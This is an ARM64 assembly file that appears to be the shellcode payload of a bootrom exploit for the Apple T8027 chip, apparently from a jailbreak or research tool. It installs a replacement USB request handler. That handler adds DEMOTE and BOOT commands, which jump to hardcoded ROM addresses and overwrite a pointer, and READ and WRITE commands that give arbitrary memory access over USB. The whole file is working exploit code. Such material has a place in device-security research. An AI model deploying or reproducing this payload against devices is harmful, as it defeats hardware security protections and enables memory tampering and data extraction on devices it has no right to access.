// Compact T8027 handler: DEMOTE/BOOT + TEST/READ/WRITE.
// Fits in the 0xCE-byte tail of the T8027 0x400 shellcode region.
// ABI: int custom_handle_usb_req(struct request *x0, uint8_t **x1)

    .text
    .p2align 2
    .globl _custom_handle_usb_req
_custom_handle_usb_req:
    stp     x29, x30, [sp, #-16]!
    mov     x8, x0
    ldrb    w12, [x0]
    ldrb    w11, [x0, #1]
    ldrh    w9,  [x0, #2]
    ldrh    w10, [x0, #4]
    ldrh    w0,  [x0, #6]

    tst     w12, #0x80
    b.eq    1f
2:  cmp     w11, #11
    b.eq    6f
    cmp     w11, #10
    b.eq    5f
    b       10f
1:  cmp     w11, #12
    b.eq    7f
    cmp     w11, #8
    b.eq    4f
    cmp     w11, #7
    b.eq    3f
    b       10f

3:  movz    x8, #0x844c
    movk    x8, #0x0001, lsl #32
    blr     x8
    mov     w0, #0
    b       11f

4:  movz    x8, #0x6e9c
    movk    x8, #0x0001, lsl #32
    blr     x8
    movz    x8, #0xdf08
    movk    x8, #0x9c01, lsl #16
    movk    x8, #0x0001, lsl #32
    movz    x9, #0x20a0
    movk    x9, #0x0001, lsl #32
    str     x9, [x8]
    mov     w0, #0
    b       11f

5:  adr     x8, 12f
    str     x8, [x1]
    mov     w0, #9
    b       11f

6:  bfi     x10, x9, #16, #16
    orr     x8, x10, #0x100000000
    str     x8, [x1]
    b       11f

7:  mov     w8, #0xffff
    cmp     w9, w8
    ccmp    w10, w8, #0, eq
    b.eq    9f
    bfi     x10, x9, #16, #16
    orr     x8, x10, #0x100000000
    ldr     x9, [x1]
    cbz     x0, 9f
8:  ldrb    w10, [x9], #1
    strb    w10, [x8], #1
    sub     x0, x0, #1
    cbnz    x0, 8b
9:  mov     w0, #0
    b       11f

10: movz    x2, #0xedec
    movk    x2, #0x0001, lsl #32
    mov     x0, x8
    ldp     x29, x30, [sp], #16
    br      x2

11: ldp     x29, x30, [sp], #16
    ret

12: .ascii  "usbliter8"
    .byte   0
